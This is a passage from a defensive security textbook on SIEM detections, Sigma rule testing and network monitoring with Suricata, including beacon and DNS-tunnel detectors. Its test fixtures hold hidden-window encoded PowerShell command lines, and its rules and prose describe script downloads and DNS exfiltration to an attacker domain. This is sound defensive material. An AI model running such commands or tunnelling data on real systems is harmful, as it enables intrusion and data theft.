title: Many SSH Login Failures From One Source
name: ssh_many_failures
id: 3e4f5a6b-7c8d-4e9f-0a1b-2c3d4e5f6a7b
status: experimental
correlation:
  type: event_count
  rules:
    - ssh_login_failure
  group-by:
    - source.ip
  timespan: 10m
  condition:
    gte: 10
level: medium
---
title: SSH Brute Force Followed by Successful Login
id: 4f5a6b7c-8d9e-4f0a-1b2c-3d4e5f6a7b8c
status: experimental
description: Ten or more failed SSH logins from one address, then a success from the same address within 10 minutes.
author: Defensive Security and Incident Response (book example)
date: 2026-12-23
tags:
  - attack.credential-access
  - attack.t1110.001
correlation:
  type: temporal_ordered
  rules:
    - ssh_many_failures
    - ssh_login_success
  group-by:
    - source.ip
  timespan: 10m
falsepositives:
  - A user who forgot their password and then got it right; rare with key-only SSH
level: high
```

Converted for Splunk, the correlation becomes a multi-part search:

```text
| multisearch
[ search event.action="ssh_login*" event.outcome="failure"

| bin _time span=10m
| stats count as event_count by _time source.ip

| search event_count >= 10 | eval event_type="ssh_many_failures" ]
[ search event.action="ssh_login" event.outcome="success" | eval event_type="ssh_login_success" ]

| eval _sigma_event_time=_time
| bin _time span=10m
| stats dc(event_type) as event_type_count min(eval(if(event_type="ssh_many_failures",_sigma_event_time,null()))) as first_ssh_many_failures min(eval(if(event_type="ssh_login_success",_sigma_event_time,null()))) as first_ssh_login_success by _time source.ip

| search event_type_count >= 2
| where first_ssh_many_failures < first_ssh_login_success
```

The Splunk version groups events into fixed 10-minute buckets (`bin _time span=10m`), so an attack that straddles a bucket boundary may be missed. That is a real limitation of many SIEM correlations, and a reason to test rules against realistic timing. A sliding window avoids it. This short script implements the same logic with a true sliding window and runs it on the events from Chapter 5:

```python
#!/usr/bin/env python3
"""bruteforce_detect.py: find N+ failed logins from one source followed by a success.

Implements the correlation rule from this chapter over ECS-style JSON lines.
Usage: python3 bruteforce_detect.py events.jsonl [--threshold 10] [--window 600]
"""
import argparse
import json
from collections import defaultdict, deque
from datetime import datetime


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("events")
    ap.add_argument("--threshold", type=int, default=10)
    ap.add_argument("--window", type=int, default=600, help="seconds")
    args = ap.parse_args()

    events = []
    with open(args.events) as f:
        for line in f:
            e = json.loads(line)
            if e["event"]["category"] == ["authentication"]:
                events.append((datetime.fromisoformat(e["@timestamp"]), e))
    events.sort(key=lambda pair: pair[0])

    failures = defaultdict(deque)          # source ip -> times of recent failures
    for ts, e in events:
        ip = e["source"]["ip"]
        recent = failures[ip]
        while recent and (ts - recent[0]).total_seconds() > args.window:
            recent.popleft()               # forget failures outside the window
        if e["event"]["outcome"] == "failure":
            recent.append(ts)
        elif len(recent) >= args.threshold:
            print(f"ALERT {ts.isoformat()} brute force then success: "
                  f"{len(recent)} failures from {ip} in {args.window}s, "
                  f"then login as {e['user']['name']} ({e['ssh']['method']})")
            recent.clear()


if __name__ == "__main__":
    main()
```

```text
$ python3 bruteforce_detect.py events.jsonl
ALERT 2026-12-22T14:11:30+00:00 brute force then success: 12 failures from 203.0.113.77 in 600s, then login as deploy (password)
$ python3 bruteforce_detect.py events.jsonl --threshold 15
$
```

The rule finds the compromise from Section 5.7 and ignores the noisy scanner, whose 40 failures were spread over ten hours and never succeeded. Raising the threshold to 15 misses the attack completely. Thresholds are a trade-off: too low and you drown in alerts, too high and slow, careful attackers slip under them. Base them on what normal looks like in your logs.

### 6.8 Worked example: unit-testing detections

A rule you have never seen fire is a rule you do not know works. Every rule should come with test events: some that must trigger it and some that must not. Most SIEMs can replay test data, but you can catch most mistakes before deployment with a small local matcher. The module below implements the common subset of Sigma matching (it is a teaching and testing aid, not a full engine):

```python
#!/usr/bin/env python3
"""sigma_mini.py: a tiny Sigma matcher for unit-testing detection rules.

Supports the common subset: field modifiers contains, startswith, endswith,
all, windash and cidr; lists (OR) and maps (AND); conditions using and, or,
not, parentheses, '1 of <pattern>' and 'all of <pattern>'. Matching is
case-insensitive, as in Sigma. It is a teaching and testing aid, not a SIEM.
"""
import fnmatch
import ipaddress
import re

import yaml

DASHES = ["-", "/", "\u2013", "\u2014", "\u2015"]   # windash: - / en dash, em dash, bar


def get_field(event, name):
    """Look up 'a.b.c' as a flat key first, then as nested dictionaries."""
    if name in event:
        return event[name]
    value = event
    for part in name.split("."):
        if not isinstance(value, dict) or part not in value:
            return None
        value = value[part]
    return value


def value_matches(actual, expected, modifiers):
    if actual is None:
        return False
    if "cidr" in modifiers:
        try:
            return ipaddress.ip_address(str(actual)) in ipaddress.ip_network(expected)
        except ValueError:
            return False
    a, e = str(actual).lower(), str(expected).lower()
    if "contains" in modifiers:
        return e in a
    if "startswith" in modifiers:
        return a.startswith(e)
    if "endswith" in modifiers:
        return a.endswith(e)
    return a == e


def expand(expected, modifiers):
    """Apply windash: one value becomes one per dash character."""
    values = expected if isinstance(expected, list) else [expected]
    if "windash" in modifiers:
        values = [v.replace("-", d, 1) for v in values for d in DASHES]
    return values


def field_matches(event, key, expected):
    name, *modifiers = key.split("|")
    values = expand(expected, modifiers)
    actual = get_field(event, name)
    test = all if "all" in modifiers else any
    return test(value_matches(actual, v, modifiers) for v in values)


def selection_matches(event, selection):
    if isinstance(selection, list):                       # list of maps: OR
        return any(selection_matches(event, s) for s in selection)
    return all(field_matches(event, k, v) for k, v in selection.items())   # map: AND


def condition_matches(event, detection):
    names = {k: selection_matches(event, v) for k, v in detection.items() if k != "condition"}

    def group(quantifier, pattern):
        hits = [v for k, v in names.items() if fnmatch.fnmatch(k, pattern.replace("them", "*"))]
        return (all(hits) if quantifier == "all" else any(hits)) and bool(hits)

    cond = detection["condition"]
    cond = re.sub(r"\b(all|1) of (\S+)",
                  lambda m: str(group(m[1], m[2])), cond)
    tokens = re.findall(r"\(|\)|\w+", cond)
    expr = []
    for t in tokens:
        if t in ("and", "or", "not", "(", ")", "True", "False"):
            expr.append(t)
        elif t in names:
            expr.append(str(names[t]))
        else:
            raise ValueError(f"unknown name in condition: {t}")
    return eval(" ".join(expr), {"__builtins__": {}})   # only True/False/and/or/not remain


def load_rule(path):
    with open(path) as f:
        return yaml.safe_load(f)


def matches(rule, event):
    return condition_matches(event, rule["detection"])
```

Test cases live in YAML next to the rules. Each rule gets positive cases, which must fire, and negative cases, which must not, including the false positives you have already filtered:

```yaml
# tests.yml: each case is an event and whether the rule should fire on it
rules/win_office_spawns_shell.yml:
  - name: macro launches PowerShell
    expect: true
    event: {ParentImage: 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE',
            Image: 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'}
  - name: Explorer launches PowerShell (normal)
    expect: false
    event: {ParentImage: 'C:\Windows\explorer.exe',
            Image: 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'}
  - name: Excel opens another Excel window (normal)
    expect: false
    event: {ParentImage: 'C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE',
            Image: 'C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE'}
rules/win_powershell_encoded_command.yml:
  - name: encoded command, dash form
    expect: true
    event: {Image: 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
            CommandLine: 'powershell.exe -NoP -W Hidden -enc SQBFAFgA', ParentImage: 'C:\Windows\explorer.exe'}
  - name: encoded command, slash form
    expect: true
    event: {Image: 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
            CommandLine: 'powershell.exe /ec SQBFAFgA', ParentImage: 'C:\Windows\explorer.exe'}
  - name: renamed binary still caught by OriginalFileName
    expect: true
    event: {Image: 'C:\Users\Public\update.exe', OriginalFileName: 'PowerShell.EXE',
            CommandLine: 'update.exe -e SQBFAFgA', ParentImage: 'C:\Windows\explorer.exe'}
  - name: SCCM client running an encoded script (filtered)
    expect: false
    event: {Image: 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
            CommandLine: 'powershell.exe -enc SQBFAFgA', ParentImage: 'C:\Windows\CCM\CcmExec.exe'}
  - name: ordinary script with -ExecutionPolicy (no encoding)
    expect: false
    event: {Image: 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
            CommandLine: 'powershell.exe -ExecutionPolicy Bypass -File backup.ps1', ParentImage: 'C:\Windows\explorer.exe'}
rules/win_kerberoasting_rc4.yml:
  - name: RC4 ticket for a user service account
    expect: true
    event: {EventID: 4769, TicketEncryptionType: '0x17', Status: '0x0', ServiceName: 'svc_sql'}
  - name: AES ticket (normal)
    expect: false
    event: {EventID: 4769, TicketEncryptionType: '0x12', Status: '0x0', ServiceName: 'svc_sql'}
  - name: RC4 ticket for a computer account (filtered)
    expect: false
    event: {EventID: 4769, TicketEncryptionType: '0x17', Status: '0x0', ServiceName: 'FILE01$'}
rules/lnx_ssh_password_login_external.yml:
  - name: password login from the internet
    expect: true
    event: {event: {action: ssh_login, outcome: success}, ssh: {method: password}, source: {ip: 203.0.113.77}}
  - name: password login from the admin network
    expect: false
    event: {event: {action: ssh_login, outcome: success}, ssh: {method: password}, source: {ip: 10.0.30.15}}
  - name: key login from the internet
    expect: false
    event: {event: {action: ssh_login, outcome: success}, ssh: {method: publickey}, source: {ip: 203.0.113.77}}
```

A runner checks every case and fails the CI build if any result is wrong:

```python
#!/usr/bin/env python3
"""run_tests.py: run every test case in tests.yml against its Sigma rule."""
import sys

import yaml

from sigma_mini import load_rule, matches

with open("tests.yml") as f:
    suites = yaml.safe_load(f)

failed = 0
for rule_path, cases in suites.items():
    rule = load_rule(rule_path)
    print(rule["title"])
    for case in cases:
        got = matches(rule, case["event"])
        ok = got == case["expect"]
        failed += not ok
        print(f"  {'ok  ' if ok else 'FAIL'} {case['name']} (fired={got})")
print(f"\n{'all tests passed' if not failed else f'{failed} test(s) failed'}")
sys.exit(1 if failed else 0)
```

```text
$ python3 run_tests.py
Office Application Spawns a Command Shell
  ok   macro launches PowerShell (fired=True)
  ok   Explorer launches PowerShell (normal) (fired=False)
  ok   Excel opens another Excel window (normal) (fired=False)
PowerShell Started With an Encoded Command
  ok   encoded command, dash form (fired=True)
  ok   encoded command, slash form (fired=True)
  ok   renamed binary still caught by OriginalFileName (fired=True)
  ok   SCCM client running an encoded script (filtered) (fired=False)
  ok   ordinary script with -ExecutionPolicy (no encoding) (fired=False)
Kerberos Service Ticket Requested With RC4 Encryption
  ok   RC4 ticket for a user service account (fired=True)
  ok   AES ticket (normal) (fired=False)
  ok   RC4 ticket for a computer account (filtered) (fired=False)
SSH Password Login From an External Address
  ok   password login from the internet (fired=True)
  ok   password login from the admin network (fired=False)
  ok   key login from the internet (fired=False)

all tests passed
```

The negative tests are as important as the positive ones. The "renamed binary" case proves the rule survives a simple evasion. The SCCM case proves the filter works, so a future edit that breaks the filter fails the build instead of flooding the SOC. When an analyst reports a new false positive, add it as a negative test before you change the rule.

Unit tests prove the logic. To prove the whole chain works (the event is logged, shipped, parsed and matched), run the real technique in a lab. **Atomic Red Team** provides small, safe tests mapped to ATT&CK techniques for exactly this purpose; Chapter 15 sets up a lab to run them.

### 6.9 Measuring alert quality

Alert fatigue is one of the biggest risks in a SOC: analysts flooded with false positives start to skim and miss the real attack. Track for each rule:

- **Volume**: alerts per day or week.
- **Precision**: the share of alerts that were true positives or useful (sometimes called fidelity).
- **Time to triage**: how long an analyst spends on an average alert.
- **Outcome**: true positive, benign true positive (real activity, but authorised), false positive.

A rule that fires 200 times a week with 1% precision costs far more than it gives. Tune it with filters for proven benign patterns, raise its threshold, combine it with other signals, or demote it to a low-severity signal used only for hunting and correlation. Many teams use a **risk-based** approach: low-fidelity rules add risk points to a user or host, and only an entity whose score crosses a threshold generates an alert.

### 6.10 Coverage: are we watching the right things?

Map each rule to the ATT&CK techniques it covers (the `tags` in each Sigma rule do this) and plot coverage on an ATT&CK Navigator layer. The result shows gaps at a glance. Two cautions apply:

- Coverage is not binary. One rule for "PowerShell" does not cover every way to abuse PowerShell. Rate coverage per technique as none, partial or good, based on testing.
- Not every technique matters equally. Prioritise techniques that threat intelligence shows are used against organisations like yours, and techniques that sit on many attack paths, such as credential dumping, remote services and scheduled tasks.

### 6.11 Triage: what happens when an alert fires

A consistent triage process makes analysts faster and decisions defensible. For each alert:

1. **Understand** the rule: read its description and response guide.
2. **Scope** the entities: which user, host, IP and process? Are they critical? Who owns them?
3. **Gather context**: what happened on that host or account in the hour before and after? Use the related-events view or pivot searches.
4. **Decide**: false positive (tune the rule), benign true positive (document), or suspicious (escalate to an incident, Chapter 12).
5. **Record** what you checked and why you decided as you did. The next analyst, and the detection engineer tuning the rule, depend on it.

### Key points

- A SIEM ingests, normalises, enriches, stores, detects and supports response; its value depends on data quality and rule quality.
- Prefer behavioural and correlation detections over indicators, which attackers change easily.
- Treat detections as code: version control, peer review, tests in CI and automated deployment.
- Write rules in Sigma and convert them with processing pipelines, so they work across SIEMs.
- Every rule needs positive and negative tests, a response guide and known false positives.
- Measure volume and precision per rule, tune continuously and map coverage to ATT&CK.

### Exercises

1. **(E)** In a Sigma detection, what is the difference between a selection written as a map and one written as a list?
2. **(E)** Why does the encoded PowerShell rule check `OriginalFileName` as well as `Image`?
3. **(M)** Plain Sigma cannot express "outside working hours". Explain where that logic usually lives instead. Then write a Sigma rule for Windows Security event 4720 (user account created) by any account other than the provisioning service account `svc_idm` (the creator is in the `SubjectUserName` field). Add two positive and two negative tests to `tests.yml` and run them.
4. **(M)** Write a Sigma rule for Windows Security event 1102 (audit log cleared) and convert it for Splunk and Lucene. What severity would you give it, and why?
5. **(M)** Change `bruteforce_detect.py` to detect **password spraying**: one source address failing against 10 or more *different* user names within 10 minutes. Test it by adding suitable events to `events.jsonl`.
6. **(H)** Choose five ATT&CK techniques relevant to your organisation (or a lab). For each, write or adapt a Sigma rule from the SigmaHQ repository, write at least one positive and one negative test, and record which log source and configuration it needs. Present the result as a coverage table.


## Chapter 7. Network Security Monitoring

Endpoints can be blinded: attackers disable agents, and some devices (printers, cameras, appliances) cannot run one at all. The network sees everything that talks. **Network security monitoring** (NSM) records and analyses traffic so you can spot intrusions and investigate them later. This chapter covers sensor placement, the two leading open-source tools, Zeek and Suricata, and analytics for two behaviours that host logs often miss: command-and-control beaconing and DNS tunnelling.

Every rule, command and script output in this chapter is real. The traffic is a synthetic capture (`lab.pcap`, about 2,000 packets) generated with Scapy to contain normal browsing and DNS, a benign management agent, a malware-style beacon, a PowerShell download and a DNS tunnel; Suricata 7.0.3 analysed it on the test machine.

### 7.1 Three kinds of network data

| Data | What it holds | Cost | Typical retention | Answers |
| --- | --- | --- | --- | --- |
| Full packet capture (PCAP) | Every byte | Very high storage | Hours to days | Exactly what was sent |
| Protocol metadata (Zeek, Suricata EVE) | Connections, DNS queries, HTTP requests, TLS details, file hashes | Moderate | Weeks to months | Who talked to whom, how, and about what |
| Flow records (NetFlow, IPFIX, cloud flow logs) | Source, destination, ports, bytes, packets, times | Low | Months | Who talked to whom, and how much |

Most teams keep flows and metadata for a long time and full packets briefly, or only for selected segments. Encryption means full packets reveal less than they used to, so metadata (destination, timing, sizes, TLS handshake details) has become the workhorse.

### 7.2 Where to put sensors

A sensor needs to see the traffic you care about. Common positions:

- **Internet edge**, just inside the firewall: all traffic in and out, the best single place to catch command and control and exfiltration.
- **Data centre or server core**: traffic between users and servers, and between servers (lateral movement).
- **In front of critical zones**: domain controllers, payment systems, industrial networks.
- **Cloud**: virtual traffic mirroring or flow logs (Chapter 11).

Feed sensors from a network **TAP** (a hardware device that copies traffic passively and reliably) or a switch **SPAN** port (cheaper, but can drop packets under load). Place edge sensors inside any NAT device, so you see internal addresses rather than one shared public address. Size sensors for peak traffic, not average, and monitor them for packet loss: a sensor dropping 30% of packets will miss things silently.

### 7.3 Zeek: turning traffic into logs

**Zeek** (formerly Bro) watches traffic and writes detailed, structured logs per protocol. It does not alert much by itself; it produces the records you search and the data your analytics run on. The most used logs:

| Log | Contents | Typical use |
| --- | --- | --- |
| `conn.log` | Every connection: endpoints, ports, protocol, duration, bytes, state | Beaconing, scanning, unusual ports, large transfers |
| `dns.log` | Queries and answers | Bad domains, tunnelling, DGA malware |
| `http.log` | Method, host, URI, user agent, status | Downloads, web attacks, odd user agents |
| `ssl.log` | TLS version, server name (SNI), certificate details, JA3/JA4 hashes when enabled | Command and control over TLS, self-signed certificates |
| `files.log` | Files seen in traffic, with hashes and MIME types | Malware downloads |
| `notice.log` | Zeek's own detections from scripts | Policy violations, known-bad patterns |

Every connection gets a **UID** that appears in all related logs, so you can pivot from a DNS query to the connection that followed and to the file it downloaded. Zeek is extensible with its own scripting language and community packages, and is a core part of platforms such as Security Onion and Corelight. (Zeek was not available on the test machine, so this chapter's examples use Suricata's EVE output, which provides equivalent metadata.)

### 7.4 Suricata: signatures and metadata

**Suricata** is an open-source intrusion detection and prevention engine. It matches traffic against **signatures**, and it also writes protocol metadata, flow records and file information to a JSON log called **EVE**. Used inline, it can block traffic (IPS mode); most deployments start in detection mode.

A Suricata rule has an **action**, a **header** and **options**:

```text
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"..."; flow:established,to_server; http.uri; content:".ps1"; endswith; sid:9000001; rev:1;)
```

Here `alert` is the action; `http` is the protocol; `$HOME_NET any -> $EXTERNAL_NET any` gives the source addresses and ports, the direction and the destination addresses and ports; and everything inside the parentheses is options that say what to match and describe the rule.

Options that use **sticky buffers** such as `http.uri`, `http.user_agent`, `http.host` and `dns.query` point the following `content` or `pcre` match at one protocol field, which makes rules faster and far more precise than searching whole packets. `sid` is the rule's unique ID; use the range your organisation reserves for local rules. `classtype` sets a category and default priority.

Write rules for your own environment, but start from a maintained ruleset. **Emerging Threats Open** is free and contains tens of thousands of rules; `suricata-update` downloads and manages it. These four local rules target behaviours in the lab capture:

```text
# book.rules: local Suricata rules for the Chapter 7 examples (sids 9000001-9000099 are local use)

alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"BOOK PowerShell script downloaded over plain HTTP"; flow:established,to_server; http.method; content:"GET"; http.uri; content:".ps1"; endswith; nocase; classtype:trojan-activity; sid:9000001; rev:1;)

alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"BOOK Windows PowerShell user agent to external host"; flow:established,to_server; http.user_agent; content:"WindowsPowerShell/"; classtype:policy-violation; sid:9000002; rev:1;)

alert dns $HOME_NET any -> any any (msg:"BOOK DNS query with a 40+ character label (possible tunnelling)"; dns.query; pcre:"/(^|\.)[a-z0-9]{40,}\./i"; threshold:type limit, track by_src, count 1, seconds 600; classtype:bad-unknown; sid:9000003; rev:1;)

alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"BOOK HTTP request with a raw IP address as the Host"; flow:established,to_server; http.host; pcre:"/^\d{1,3}(\.\d{1,3}){3}(:\d+)?$/"; threshold:type limit, track by_src, count 1, seconds 3600; classtype:bad-unknown; sid:9000004; rev:1;)
```

The `threshold` option on the last two rules limits alerting to once per source in the window, so a tunnel sending hundreds of queries produces one alert rather than hundreds. Always test rules before deployment. `-T` checks syntax; then run the engine over a capture with `-r`:

```text
$ suricata -T -S book.rules --set vars.address-groups.HOME_NET="[10.0.0.0/8,172.16.0.0/12,192.168.0.0/16]"
i: suricata: This is Suricata version 7.0.3 RELEASE running in SYSTEM mode
i: suricata: Configuration provided was successfully loaded. Exiting.
$ suricata -r lab.pcap -S book.rules -k none \
    --set vars.address-groups.HOME_NET="[10.0.0.0/8,172.16.0.0/12,192.168.0.0/16]" -l out
i: pcap: read 1 file, 2068 packets, ...
$ jq -r 'select(.event_type=="alert") | [.timestamp[11:19], .src_ip, .dest_ip, .alert.signature_id, .alert.signature] | @tsv' out/eve.json
09:05:00	10.0.10.25	198.51.100.66	9000004	BOOK HTTP request with a raw IP address as the Host
09:20:00	10.0.10.40	203.0.113.50	9000001	BOOK PowerShell script downloaded over plain HTTP
09:20:00	10.0.10.40	203.0.113.50	9000002	BOOK Windows PowerShell user agent to external host
09:20:00	10.0.10.40	203.0.113.50	9000004	BOOK HTTP request with a raw IP address as the Host
09:33:28	10.0.10.31	10.0.20.53	9000003	BOOK DNS query with a 40+ character label (possible tunnelling)
```

`-S` loads only the given rule file (use `-s` to add it to the normal ruleset), and `-k none` turns off checksum validation, which synthetic captures often fail. Each alert in EVE carries the full context (flow ID, HTTP fields, and with the right settings the payload), so an analyst can pivot straight to the related DNS, flow and file records.

### 7.5 Worked example: reading the alerts

The four alerts tell a story worth following up:

- At 09:20, laptop `10.0.10.40` fetched `update.ps1` over plain HTTP from a raw IP address, using Windows PowerShell's own user agent. Three rules fired on the same request, which raises confidence. This looks like a script being pulled down and run, a common second stage after a malicious document. Next steps: find the process on `10.0.10.40` that made the request (EDR or Sysmon event 3), check what it did next, and look up `203.0.113.50` in your threat intelligence and proxy logs for other clients.
- At 09:05, laptop `10.0.10.25` made an HTTP request to `198.51.100.66` on port 8080 with an IP address as the Host header. On its own this is weak (some software does it legitimately). The analytics in the next section show why it matters.
- At 09:33, `10.0.10.31` sent a DNS query with a label of more than 40 characters. Again weak alone; Section 7.7 confirms it.

Notice that a single weak alert is easy to dismiss. Combining network evidence with host evidence, and signatures with behavioural analytics, is what turns noise into a confident finding.

### 7.6 Beaconing

Malware that has infected a machine usually checks in with its controller on a timer: every minute, every hour, with a little random **jitter** to look less regular. People do not browse that way. Measuring how regular the gaps are between connections from one host to one destination exposes beacons. A good simple measure is the **coefficient of variation** (CV): the standard deviation of the gaps divided by their mean. A CV near 0 means clockwork regularity.

```python
#!/usr/bin/env python3
"""beacon_detect.py: find hosts that connect to the same destination at regular intervals.

Reads Suricata EVE JSON (flow events) and scores each (source, destination, port)
pair by how regular the gaps between connections are. Malware 'beacons' to its
controller on a timer; people and most software do not.
Usage: python3 beacon_detect.py eve.json [--min-conns 10] [--max-cv 0.15]
"""
import argparse
import json
import statistics
from collections import defaultdict
from datetime import datetime


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("eve")
    ap.add_argument("--min-conns", type=int, default=10)
    ap.add_argument("--max-cv", type=float, default=0.15,
                    help="maximum coefficient of variation (stdev / mean) of the gaps")
    args = ap.parse_args()

    starts = defaultdict(list)
    with open(args.eve) as f:
        for line in f:
            e = json.loads(line)
            if e.get("event_type") != "flow" or e.get("proto") != "TCP":
                continue
            key = (e["src_ip"], e["dest_ip"], e["dest_port"])
            starts[key].append(datetime.strptime(e["flow"]["start"], "%Y-%m-%dT%H:%M:%S.%f%z"))

    results = []
    for key, times in starts.items():
        if len(times) < args.min_conns:
            continue
        times.sort()
        gaps = [(b - a).total_seconds() for a, b in zip(times, times[1:])]
        mean = statistics.mean(gaps)
        cv = statistics.pstdev(gaps) / mean if mean else 0.0
        results.append((cv, key, len(times), mean))

    print(f"{'source':<14}{'destination':<16}{'port':>5}{'conns':>7}{'mean gap':>10}{'cv':>7}  verdict")
    for cv, (src, dst, port), n, mean in sorted(results):
        verdict = "BEACON?" if cv <= args.max_cv else ""
        print(f"{src:<14}{dst:<16}{port:>5}{n:>7}{mean:>9.1f}s{cv:>7.3f}  {verdict}")


if __name__ == "__main__":
    main()
```

```text
$ python3 beacon_detect.py out/eve.json
source        destination      port  conns  mean gap     cv  verdict
10.0.10.25    10.0.20.10        443     13    300.0s  0.000  BEACON?
10.0.10.25    198.51.100.66    8080     60     59.8s  0.026  BEACON?
10.0.10.25    93.184.1.1         80     15    196.6s  0.727  
```

Two pairs look regular. The connection to `10.0.20.10` every 300 seconds exactly is the company's own management agent checking in: a **benign true positive**. Real environments are full of these (update clients, monitoring agents, cloud sync), so beacon detection needs an allowlist of known services, built over the first weeks of running it. The connection from `10.0.10.25` to `198.51.100.66:8080` every 60 seconds, with a CV of 0.026 (about plus or minus 3 seconds of jitter), to an external IP with no domain name, for an hour, matches malware command and control and ties in with the weak alert from Section 7.5. The person visiting a news site repeatedly has a CV of 0.727, as human behaviour does.

Attackers know about beacon detection and use large jitter, long sleep times (hours or days) and legitimate cloud services as relays. Analyse longer windows (a day or a week), combine timing with other signals (no DNS lookup before the connection, rare destination across the whole organisation, small and constant request sizes) and treat the score as a lead for investigation, not a verdict.

### 7.7 DNS tunnelling

DNS is allowed almost everywhere, so attackers use it to smuggle data: they encode chunks of a stolen file into subdomains of a domain they control (`<encoded-data>.t.attacker.example`), and their authoritative name server collects the queries. Signs of a tunnel are many unique subdomains under one parent domain, long labels, high randomness (entropy) in the labels and unusual record types such as TXT.

```python
#!/usr/bin/env python3
"""dns_tunnel_detect.py: score domains for signs of DNS tunnelling.

Reads Suricata EVE JSON (dns query events). For each parent domain it counts
unique subdomains and measures label length and randomness (Shannon entropy).
Tunnels encode data in subdomains, so they show many long, random, unique names.
Usage: python3 dns_tunnel_detect.py eve.json
"""
import json
import math
import sys
from collections import Counter, defaultdict


def entropy(text):
    counts = Counter(text)
    return -sum(c / len(text) * math.log2(c / len(text)) for c in counts.values())


def parent_domain(name):
    # Simplification: last two labels. Use a public-suffix list (e.g. the
    # 'tldextract' package) in production so 'example.co.uk' is handled correctly.
    return ".".join(name.rstrip(".").split(".")[-2:])


def main(path):
    domains = defaultdict(lambda: {"queries": 0, "names": set(), "clients": set(), "types": Counter()})
    with open(path) as f:
        for line in f:
            e = json.loads(line)
            if e.get("event_type") != "dns" or e["dns"].get("type") != "query":
                continue
            name = e["dns"]["rrname"].lower()
            d = domains[parent_domain(name)]
            d["queries"] += 1
            d["names"].add(name)
            d["clients"].add(e["src_ip"])
            d["types"][e["dns"]["rrtype"]] += 1

    print(f"{'domain':<24}{'queries':>8}{'unique':>8}{'max len':>8}{'entropy':>8}  types        score")
    rows = []
    for domain, d in domains.items():
        subs = [n[: -len(domain)].rstrip(".") for n in d["names"]]
        longest = max((len(s) for s in subs), default=0)
        first_labels = [s.split(".")[0] for s in subs if s]
        ent = max((entropy(lbl) for lbl in first_labels), default=0.0)
        # Simple additive score; each signal alone is weak, together they are strong.
        score = (len(d["names"]) >= 20) + (longest >= 40) + (ent >= 3.5) + \
                (d["types"]["TXT"] / d["queries"] > 0.5)
        types = ",".join(f"{t}:{c}" for t, c in d["types"].most_common(2))
        rows.append((score, domain, d["queries"], len(d["names"]), longest, ent, types))
    for score, domain, q, uniq, longest, ent, types in sorted(rows, reverse=True):
        print(f"{domain:<24}{q:>8}{uniq:>8}{longest:>8}{ent:>8.2f}  {types:<12}{score:>4}/4")


if __name__ == "__main__":
    main(sys.argv[1])
```

```text
$ python3 dns_tunnel_detect.py out/eve.json
domain                   queries  unique max len entropy  types        score
exfil-example.net             39      39      55    4.69  TXT:39         4/4
example.org                   24       1       4    2.00  A:24           0/4
example.net                   25       1       7    2.81  A:25           0/4
example.com                   78       3       5    2.32  A:78           0/4
corp.example                  23       1       8    2.50  A:23           0/4
```

`exfil-example.net` scores on every signal: 39 queries, all unique, labels up to 55 characters, entropy of 4.69 bits per character (random base32 data sits near the maximum of 5 bits for a 32-character alphabet; English words are much lower) and only TXT queries. That is about 1.9 KB of base32 text, the encoding of the 1,200-byte file the lab tunnel sent. Content delivery networks and some security products also use long, random-looking subdomains, so check the top results by hand and allowlist known services.

The best defense against DNS tunnelling is architectural: clients may only query your own resolvers (Chapter 4), and those resolvers log everything and block newly registered and known-bad domains.

### 7.8 Encrypted traffic

Most traffic is now encrypted with TLS, but the handshake still reveals a lot:

- **Server name (SNI)** in the client hello, showing which site the client asked for. (Encrypted Client Hello, now being deployed, hides it for supporting sites.)
- **Certificates** in TLS 1.2: self-signed certificates, very new certificates, or certificates whose names do not match the SNI are suspicious. TLS 1.3 encrypts the certificate, so this works less often.
- **Client fingerprints** such as **JA3** and its successor **JA4**, which hash the client hello's parameters. A given malware family often produces a distinctive fingerprint, though fingerprints can be shared by legitimate software and changed by attackers.
- **Timing and sizes**: beacons, long-lived connections and large uploads are visible without decryption.

### 7.9 Exfiltration and large transfers

Data theft shows up as unusual outbound volume. From flow or connection logs, total the bytes each internal host sends to each external destination per day, and alert on hosts that send far more than their own baseline or that upload large amounts to destinations nobody else in the organisation uses (cloud storage accounts, file-sharing sites, raw IP addresses). Ratio of bytes sent to bytes received is a useful feature: normal browsing downloads much more than it uploads, while exfiltration does the opposite.

### Key points

- Combine long-retention flow and metadata with short-retention full packets.
- Place sensors at the internet edge (inside NAT), the server core and in front of critical zones, fed by TAPs where possible, and monitor sensor packet loss.
- Zeek writes rich protocol logs linked by connection UID; Suricata adds signature alerts and similar metadata in EVE JSON.
- Use sticky buffers in Suricata rules, start from a maintained ruleset, thresholds to control volume, and test every rule against captures.
- Beacons show up as regular connection timing; DNS tunnels as many long, random, unique subdomains. Both need allowlists of benign services.
- Encrypted traffic still reveals destinations, fingerprints, timing and volume.

### Exercises

1. **(E)** What is the difference between a TAP and a SPAN port, and why does it matter for a busy sensor?
2. **(E)** In the rule `alert dns $HOME_NET any -> any any (... dns.query; pcre:"/(^|\.)[a-z0-9]{40,}\./i"; ...)`, what does the `dns.query` keyword do?
3. **(M)** Write a Suricata rule that alerts when an internal host requests any URI ending in `.hta` or `.vbs` over HTTP from an external server. Generate a test capture with Scapy (or use the generator described in Appendix D) and prove it fires.
4. **(M)** Extend `beacon_detect.py` to accept an allowlist file of destination IP addresses and ports and to skip those pairs. Run it with `10.0.20.10:443` allowlisted.
5. **(M)** A legitimate content delivery network shows up in `dns_tunnel_detect.py` with a score of 3/4. Which signal is it most likely missing, and how would you add an allowlist that does not blind you to a tunnel through a similar-looking domain?
6. **(H)** Write `exfil_detect.py`, which reads EVE flow events, totals bytes sent from each internal host to each external destination, and flags any pair where the host sent more than 100 MB and the upload-to-download ratio is above 5. Create test data for one positive and one negative case.


## Chapter 8. Threat Hunting and Threat Intelligence

